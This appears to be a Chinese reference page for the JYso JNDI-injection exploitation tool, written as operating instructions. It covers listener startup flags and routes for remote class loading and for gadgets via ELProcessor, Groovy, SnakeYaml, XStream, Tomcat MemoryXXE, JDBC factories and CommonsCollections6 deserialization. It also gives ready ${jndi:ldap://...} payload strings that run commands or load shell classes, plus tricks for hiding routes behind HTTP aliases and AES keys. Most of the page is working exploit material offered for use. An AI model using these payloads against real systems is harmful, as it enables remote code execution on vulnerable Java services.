# JNDI 服务与路由

## 何时读这个文件

- 需要启动 `-j` 模式
- 需要构造 LDAP / RMI / HTTP / LDAPS 监听
- 需要从目标依赖出发选 `/basic`、`/elprocessor`、`/groovy`、`/jdbc1`、`/ldap2rmi`、`/snakeyaml`、`/xstream`、`/memoryxxe`
- 需要 HTTP alias / HTTP route / AES 隐藏

## 启动参数

- `-i, --ip`：监听地址
- `-lP, --ldapPort`：LDAP 端口，默认 `1389`
- `-rP, --rmiPort`：RMI 端口，默认 `1099`
- `-hP, --httpPort`：HTTP 端口，默认 `3456`
- `-lPs, --ldapsPort`：LDAPS 端口，默认 `1669`
- `-u, -p`：LDAP 绑定账号/密码
- `-t`：TLS 转发
- `-cF, -kP`：JKS 文件与密码
- `-ak`：AES 路由 key

## 常用启动

```bash
java -jar JYso-<version>.jar -j
java -jar JYso-<version>.jar -j -i 127.0.0.1 -u 'dc=ex' -p '123456'
java -jar JYso-<version>.jar -j -t -cF cert.jks -kP 123456
```

## 路由选择

### 远程类加载

- `ldap://127.0.0.1:1389/basic/M-LF-shell.class`
- `rmi://127.0.0.1:1099/basic/M-LF-shell.class`

注意：Oracle JDK `11.0.1 / 8u191 / 7u201 / 6u211` 及以后默认关闭 LDAP 远程 codebase。

### 本地工厂 / 本地库利用

- ELProcessor：依赖 `javax.el.ELProcessor`
  - `ldap://127.0.0.1:1389/elprocessor/M-LF-shell.class`
- Groovy：依赖 `groovy.lang.GroovyShell`
  - `ldap://127.0.0.1:1389/groovy/command/calc`
- SnakeYaml：依赖 `org.yaml.snakeyaml.Yaml`
  - `ldap://127.0.0.1:1389/snakeyaml/url/base64/<url-b64>`
- XStream：依赖 `com.thoughtworks.xstream.XStream`
  - `ldap://127.0.0.1:1389/xstream/command/calc`
- MemoryXXE：Tomcat `MemoryUserDatabaseFactory`
  - `ldap://127.0.0.1:1389/memoryxxe/url/base64/<xml-url-b64>`

### 反序列化与桥接

- `Deserialization`：把 gadget 字节放入 `javaSerializedData`
- `ldap2rmi`：通过 `javaRemoteLocation` 把 LDAP 转成 RMI 语义
  - `ldap://127.0.0.1:1389/ldap2rmi/<rmi-args>`

### JDBC

- `jdbc1`：JDK `< 20`
- 模板：`ldap://<host>:1389/jdbc1/<driver>/<factory>/base64/<jdbc-url-b64>`
- 可选 factory 包括 Tomcat DBCP / Commons DBCP / Druid / Tomcat JDBC Pool

## 路由隐藏

### `setPathAlias`

先把长参数放 HTTP：

- LDAP：`${jndi:ldap://127.0.0.1:1389/Deserialization/CommonsCollections6/sethttp}`
- HTTP：`http://127.0.0.1:3456/setPathAlias?a=whoami`

### `setRoute`

当路由本身完全不可控：

- LDAP：`${jndi:ldap://127.0.0.1:1389/}`
- HTTP：`http://127.0.0.1:3456/setRoute?a=Deserialization/CommonsCollections6/command/Base64/d2hvYW1p`

### AES 路由

```bash
java -jar JYso-<version>.jar -j -ak 3yWm2mOpXudIPTqM
```
